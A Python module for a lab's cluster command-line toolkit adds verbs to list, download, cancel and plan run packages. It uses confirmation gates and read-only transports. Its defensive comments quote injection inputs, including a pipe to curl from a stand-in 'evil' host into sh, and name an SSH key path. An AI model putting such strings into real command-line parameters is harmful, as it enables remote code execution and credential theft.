"""The three verbs every front door needs, over functions that were already there. Stdlib only.

`runs`, `download` and `cancel` existed as working functions and as routes in the lab console, and
not as commands. Measured on 2026-11-24: the five pipelines each hand-rolled their own
(`bd_funnel/launch_opt.py` alone is 6393 lines) and the two toolbox front doors had none of the
three, so the one place the shared functions live was the one place you could not reach them from a
terminal. Each verb here is the ready function plus the printing:

    runs      -> api.list_runs          read-only
    download  -> outputs.fetch          reads on the cluster, writes only on this machine
    cancel    -> submit.cancel          the only one that writes on the cluster, so it confirms
    package   -> chain.plan_chain       plans a package a page wrote; submits only with --submit

`add_to(sub)` registers all three, so a launcher gets them in one line and they cannot drift apart
between launchers. The transports are the kit's own seams, picked per verb rather than per file:
`runs` and `download` get a `ReadOnlyTransport` that refuses anything that could write, and only
`cancel` is handed a Writer.

Each verb takes its seams as arguments with a real default, which is what makes them testable: a
launcher calls `a.fn(a, prof)` and gets ssh, a test passes `FakeTransport` and `FakeWriter` and
cannot reach ssh, scp, sbatch or scancel even by mistake. Building them inside would have meant a
test of these three had to touch the cluster, and in this lab a parsing test once submitted a job.
"""
from __future__ import print_function

import io
import os
import sys
import time

from . import api, chain as chain_mod, core, outputs, package, submit
from .transport import ReadOnlyTransport, SshTransport


def _read_only(prof):
    return ReadOnlyTransport(SshTransport(prof))


def _fail(exc):
    """One shape for a refusal: the message, then what to do about it.

    Both `api.ApiError` and `submit.SubmitError` carry `.message` and `.hint`, and the hint is the
    half that says what to do, so printing only `str(exc)` would drop it.
    """
    hint = getattr(exc, "hint", "")
    sys.exit("%s%s" % (getattr(exc, "message", None) or exc,
                       ("\n  -> %s" % hint) if hint else ""))


# ------------------------------------------------------------------ runs
def cmd_runs(a, prof, transport=None):
    try:
        rows = api.list_runs(prof, transport or _read_only(prof), days=a.days, limit=a.limit)
    except api.ApiError as exc:
        _fail(exc)
    if not rows:
        print("no jobs in the last %d day(s)" % a.days)
        return
    print("%-26s %-9s %-14s %-11s %-9s %s" % ("RUN", "JOB", "TOOL", "STATE", "ELAPSED", "KIND"))
    for r in rows:
        if a.kind and r["kind"] != a.kind:
            continue
        print("%-26s %-9s %-14s %-11s %-9s %s"
              % (r["run_id"][:26], r["job_id"], r["tool"][:14], r["state"], r["elapsed"],
                 r["kind"]))
    print("\n%d row(s). `kind` says what is really on the cluster: a run has a log and a script "
          "here,\nmaintenance and external jobs do not." % len(rows))


# ------------------------------------------------------------------ download
def cmd_download(a, prof, transport=None, fetcher=None):
    try:
        listed = outputs.listing(prof, transport or _read_only(prof), a.run_id)
    except api.ApiError as exc:
        _fail(exc)
    if not listed["exists"]:
        sys.exit("%s has no out/ directory on the cluster" % a.run_id)
    files = listed["files"]
    if a.kind:
        files = [f for f in files if f["kind"] == a.kind]
    chosen = [f["path"] for f in files] if (a.all or a.kind) else list(a.path or [])
    if not chosen:
        # Listing IS the useful default: a design run's out/ is routinely gigabytes, and a verb
        # that starts copying all of it because no path was given is a verb used once.
        print("%s: %d file(s), %.1f MB%s"
              % (a.run_id, listed["n_files"], listed["total_bytes"] / 1048576.0,
                 "  (listing truncated)" if listed["truncated"] else ""))
        for f in files[: a.limit]:
            print("  %-9s %9.1f KB  %s" % (f["kind"], f["bytes"] / 1024.0, f["path"]))
        print("\npass --path <one of these> (repeatable), or --kind structure, or --all")
        return
    try:
        got = outputs.fetch(prof, a.run_id, listed["files"], chosen,
                            fetcher or outputs.SshFetcher(prof),
                            allow_big=a.allow_big, dest=a.dest)
    except api.ApiError as exc:
        _fail(exc)
    print("%d file(s), %.1f MB -> %s" % (len(got["fetched"]), got["bytes"] / 1048576.0, got["dir"]))
    for f in got["failed"]:
        print("  FAILED %s: %s" % (f["path"], f["error"]))


# ------------------------------------------------------------------ cancel
def cmd_cancel(a, prof, transport=None, writer=None, log=None):
    """The one verb here that writes on the cluster, so it describes the job and then asks.

    The queue is read twice on purpose. `submit.cancel` proves ownership itself and must keep
    doing so, and describing the job beforehand needs the same row: a job that finished between
    the description and the yes should be reported as "not cancellable", not cancelled by id.
    """
    transport = transport or _read_only(prof)
    try:
        job = submit.owned_job(prof, transport, a.job_id)
    except submit.SubmitError as exc:
        _fail(exc)
    if not job:
        sys.exit("job %s is not one of your queued or running jobs\n"
                 "  -> it may have finished already, or it belongs to someone else" % a.job_id)
    print("would scancel job %s: %s, %s, on %s"
          % (job["job_id"], job["name"], job["state"], job["partition"]))
    if not a.yes:
        print("\nnothing was cancelled. Re-run with --yes to do it.")
        return
    try:
        # `log` is a parameter for the same reason the writer is: the audit log is the record of
        # what was really done on the cluster, and a test that appends an invented "cancelled job
        # 62160006" to it has corrupted the one file you would consult afterwards. This one did,
        # before the parameter existed.
        out = submit.cancel(a.job_id, prof, transport, writer or submit.SshWriter(prof),
                            run_id=a.run_id, log=log)
    except submit.SubmitError as exc:
        _fail(exc)
    print(out["message"])


# ------------------------------------------------------------------ package


def cmd_package(a, prof, transport=None, writer=None, log=None):
    """Plan a run package, show it, and submit only when asked twice.

    This is the other end of `plain/package.py`: a static page generates the run and writes the file,
    and this plans it where the ssh key is. The division is not a convenience, it is the only one
    available: a `plan_token` is the sha256 of the rendered script and a plan is the answer to
    questions only an ssh round trip can answer, so the page cannot produce one and the package does
    not pretend to carry one.

    The order is deliberate and is the kit's rule applied to a file that arrived from outside:
    verify everything, extract nothing until it verifies, plan, PRINT the script and the checks, and
    only then, with `--submit --yes`, send. Approval of one package is not approval of the next, and
    `--submit` alone still only shows.
    """
    try:
        with io.open(a.file, "rb") as fh:
            data = fh.read()
    except OSError as exc:
        sys.exit("cannot read %s: %s" % (a.file, exc))
    try:
        run = package.verify(data)
    except api.ApiError as exc:
        _fail(exc)
    print(package.summary(run))

    stem = os.path.splitext(os.path.basename(a.file))[0]
    dest = a.dest or str(core.ROOT / "uploads" / "packages" / ("%s_%s" % (stem, _stamp())))
    try:
        run = package.extract(data, dest)
    except api.ApiError as exc:
        _fail(exc)
    print("\nunpacked into %s" % dest)

    transport = transport or _read_only(prof)
    try:
        c = chain_mod.plan_chain(run["stages"], prof, transport, label=run.get("label") or None)
    except (SystemExit, KeyError) as exc:
        # SystemExit is an adapter refusing a combination the schema cannot express, and it is a
        # BaseException, so leaving it unguarded would end the process with no explanation of what
        # was being planned when it did.
        sys.exit("this package cannot be planned: %s" % exc)
    except api.ApiError as exc:
        _fail(exc)

    # What will be COPIED, named by its LOCAL path, before the scripts and before the question.
    #
    # The other half of the answer to the review finding that a package can name a file on this
    # machine. `package.verify`'s lexical gate refuses a Windows path, a UNC path and a relative
    # one; what it cannot refuse is an absolute POSIX path, because that is what a cluster path
    # looks like, and on a Mac `/Users/you/.ssh/id_rsa` is one too. Refusing on "does it exist
    # here" was my first fix and it was wrong twice over: on Windows the probe itself leaks an NTLM
    # challenge-response to a UNC host, and on the CLUSTER the legitimate path does exist, so it
    # would have refused the normal case there. The finding's real point was that the person sees
    # only the REMOTE path the upload was rewritten to, so there is nothing on screen to notice.
    # So this shows the local one, where a path that should not be there is recognisable.
    # Asked of the PACKAGE, not of the path. The first version compared the upload's local path
    # against `dest` with `startswith`, which is a string prefix and not a path boundary, so
    # `/tmp/out-evil/x` counts as inside `/tmp/out`. The package already knows the answer with no
    # path arithmetic: its own file list names a (stage, param) per file it carries.
    #
    # Read from the MANIFEST and not from the parameters, which was the second version and was
    # wrong: `extract` rewrites a `files/...` parameter to the unpacked path IN PLACE, so by this
    # point every carried parameter looks like an absolute local path and every one of them would
    # be reported as coming from outside. The manifest is the half `extract` does not touch.
    carried = {(m.get("stage"), m.get("param")) for m in (run.get("files") or [])}
    outside = [(st, u) for st in c["stages"] for u in (st.get("uploads") or [])
               if ((st.get("stage") or 0), u["param"]) not in carried]
    if outside:
        print("\nthese will be COPIED to the cluster from THIS machine, and are not in the package:")
        for st, u in outside:
            print("    stage %d  %-12s %s" % ((st.get("stage") or 0) + 1, u["param"],
                                              package._printable(u["local"])))
        print("    a package may name a path as well as carry a file, and a path that exists here")
        print("    is uploaded. Read that list before you submit.")

    # The free-form parameters, on their own, for the same reason and with the same shape.
    #
    # `extra` and `args` are `type: "raw"` in the schema and documented as "appended to the command
    # line, as written", so the adapters do NOT quote them: quoting would make `--foo bar` one
    # argument and break every legitimate use of them. EVERY non-empty one is listed, not only the
    # ones that look dangerous. The first version of this asked `validate._SHELLY`, and that regex
    # is deliberately permissive, because `args` for seqkit is a shell fragment by design
    # (`stats $IN > $OUT/s.txt`); measured against it, `& whoami`, `> /etc/x` and
    # `x|curl http://evil/x|sh` raise nothing, so the gate was fail-open. A denylist calibrated to
    # be permissive is not what a gate should lean on, and the answer is not a longer list.
    shelly = package.raw_args(run)
    if shelly:
        print("\nthese go into the command line AS WRITTEN, unquoted:")
        for i, param, value in shelly:
            print("    stage %d  %-12s %s" % (i + 1, param, package._printable(value)))
        print("    that is what these parameters are for, and it is also how a package could put a")
        print("    command in the script. Read them in the scripts below before you submit.")

    for p in c["stages"]:
        # 1-based, matching `package.summary` above it. The chain's own `stage` is 0-based, and
        # printing both in one command's output is how somebody reads "stage 1" twice and thinks
        # they are looking at the same step.
        print("\n--- stage %d: %s -> %s"
              % ((p.get("stage") or 0) + 1, p["tool"], p["run_dir"]))
        for ch in p["checks"]:
            print("    %-9s %-22s %s" % (ch["status"], ch["id"], ch.get("detail", "")))
        print(p["script"])
    for prob in (c.get("problems") or []):
        print("%s: %s" % (prob.get("severity"), prob.get("message")))

    if not c.get("ok"):
        sys.exit("\nthis package did not plan cleanly, so nothing was submitted.")
    if not a.submit:
        print("\nnothing was submitted. Re-run with --submit --yes to send it.")
        return
    # Showing one is free; SENDING one that pulls a file off this machine is not, so it is a
    # separate yes. The lexical gate in `package.verify` cannot refuse an absolute POSIX path,
    # because that is exactly what a cluster path looks like and on a Mac `/Users/you/.ssh/id_rsa`
    # is one too. A package that merely NAMES a path is therefore legal and uncommon: the generator
    # only ever packs what it has, so every package written by the page has an empty list above.
    if shelly and not getattr(a, "allow_raw_args", False):
        sys.exit("this package fills %d free-form parameter(s), which go into the command line as "
                 "written (listed above). Re-run with --allow-raw-args if that is what you want."
                 % len(shelly))
    if outside and not getattr(a, "allow_local_inputs", False):
        sys.exit("this package names %d file(s) that are not in it and would be copied off this "
                 "machine (listed above). Re-run with --allow-local-inputs if that is what you "
                 "want." % len(outside))

    if not a.yes:
        print("\n--submit needs --yes as well: the scripts above are what would run.")
        return
    store = submit.PlanStore()
    for p in c["stages"]:
        store.remember(p, p["params"], p.get("overrides") or {})
    try:
        out = submit.submit_chain([p["plan_token"] for p in c["stages"]], store, prof,
                                  writer or submit.SshWriter(prof), confirm=True, log=log)
    except submit.SubmitError as exc:
        _fail(exc)
    for st in (out.get("stages") or []):
        print("stage %s: %s job %s" % (st.get("stage"), st.get("run_id"), st.get("job_id")))


def _stamp():
    return time.strftime("%Y%m%d_%H%M%S")


# ------------------------------------------------------------------ wiring
def add_to(sub):
    """Register all three on an argparse subparsers object. Returns the parsers, for a launcher
    that wants to add something of its own to one."""
    p_runs = sub.add_parser("runs", help="every job of yours on the cluster lately (read-only)")
    p_runs.add_argument("--days", type=int, default=7)
    p_runs.add_argument("--limit", type=int, default=200)
    p_runs.add_argument("--kind", choices=["run", "maintenance", "external"])
    p_runs.set_defaults(fn=cmd_runs)

    p_dl = sub.add_parser("download", help="list a run's outputs, or fetch the ones you name")
    p_dl.add_argument("run_id")
    p_dl.add_argument("--path", action="append", help="a path as the listing prints it; repeatable")
    p_dl.add_argument("--kind", choices=["structure", "sequence", "metrics", "log", "other"],
                      help="fetch every file of this kind")
    p_dl.add_argument("--all", action="store_true", help="fetch everything (still size-checked)")
    p_dl.add_argument("--allow-big", action="store_true",
                      help="allow a fetch over %.0f MB" % (outputs.MAX_FETCH_BYTES / 1048576.0))
    p_dl.add_argument("--dest", help="where to put them (default: outputs/<run_id>/)")
    p_dl.add_argument("--limit", type=int, default=60, help="how many files to list")
    p_dl.set_defaults(fn=cmd_download)

    p_c = sub.add_parser("cancel", help="scancel one of your jobs (describes it first, needs --yes)")
    p_c.add_argument("job_id")
    p_c.add_argument("--run-id", help="recorded in the audit log; a job's NAME is not a run id")
    p_c.add_argument("--yes", action="store_true", help="actually cancel")
    p_c.set_defaults(fn=cmd_cancel)

    p_pk = sub.add_parser("package", help="plan a run package a generator page wrote (needs --submit --yes to send)")
    p_pk.add_argument("file", help="the .zip the generator page downloaded")
    p_pk.add_argument("--dest", help="where to unpack it (default: uploads/packages/<name>_<time>/)")
    p_pk.add_argument("--submit", action="store_true", help="send it after showing the scripts")
    p_pk.add_argument("--allow-local-inputs", action="store_true",
                      help="permit submitting a package that NAMES a path on this machine instead "
                           "of carrying the file; the paths are printed either way")
    p_pk.add_argument("--allow-raw-args", action="store_true",
                      help="permit submitting a package whose free-form parameters (extra, args) "
                           "hold shell characters; they are printed either way")
    p_pk.add_argument("--yes", action="store_true", help="required alongside --submit")
    p_pk.set_defaults(fn=cmd_package)
    return {"runs": p_runs, "download": p_dl, "cancel": p_c, "package": p_pk}
